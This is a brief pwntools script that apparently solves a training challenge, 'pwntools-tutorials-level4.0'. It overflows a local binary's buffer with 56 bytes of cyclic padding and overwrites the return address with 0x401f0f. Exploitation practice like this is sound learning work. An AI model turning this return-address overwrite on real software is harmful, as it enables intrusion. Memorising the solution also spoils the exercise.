from pwn import *

#Set architecture,OS and log level
context(arch="amd64",os="linux",log_level="info")

#Load binary and execute it as a new process
path = "/challenge/pwntools-tutorials-level4.0"
p = process(path)

#Craft and send payload

payload = cyclic(56) + p64(0x401f0f)
p.sendline(payload)
print(p.recvall().decode())